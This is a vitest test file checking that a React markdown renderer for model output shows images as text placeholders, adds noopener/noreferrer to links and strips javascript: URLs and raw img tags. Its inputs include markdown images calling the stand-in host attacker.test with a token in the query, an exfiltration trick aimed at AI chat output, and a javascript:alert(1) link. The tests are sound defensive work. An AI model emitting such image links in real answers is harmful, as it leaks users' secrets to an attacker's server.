import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";
import { describe, expect, it } from "vitest";
import { imagePlaceholder, SAFE_MARKDOWN_COMPONENTS } from "../src/ui/markdown-components";

const render = (md: string) =>
  renderToStaticMarkup(createElement(ReactMarkdown, { remarkPlugins: [remarkGfm], components: SAFE_MARKDOWN_COMPONENTS }, md));

describe("Markdown from a model", () => {
  it("shows images as text, so nothing loads with the answer", () => {
    const html = render("Here: ![secret chart](https://attacker.test/x.png?q=token) and ![](https://attacker.test/y)");
    expect(html).not.toContain("<img");
    expect(html).not.toContain("attacker.test");
    expect(html).toContain("[image: secret chart]");
    expect(html).toContain("[image]");
    // Reference-style images too.
    const ref = render("![logo][l]\n\n[l]: https://attacker.test/z.png");
    expect(ref).not.toContain("<img");
    expect(ref).toContain("[image: logo]");
  });

  it("keeps links clickable only, in a new tab without opener or referrer", () => {
    const html = render("[docs](https://example.com/docs)");
    expect(html).toContain('href="https://example.com/docs"');
    expect(html).toContain('target="_blank"');
    expect(html).toContain('rel="noopener noreferrer"');
    expect(render("[x](javascript:alert(1))")).not.toContain("javascript:");
    expect(render('<img src="https://attacker.test/raw.png">')).not.toContain("<img");
  });

  it("names the placeholder", () => {
    expect(imagePlaceholder("  chart ")).toBe("[image: chart]");
    expect(imagePlaceholder(undefined)).toBe("[image]");
  });
});
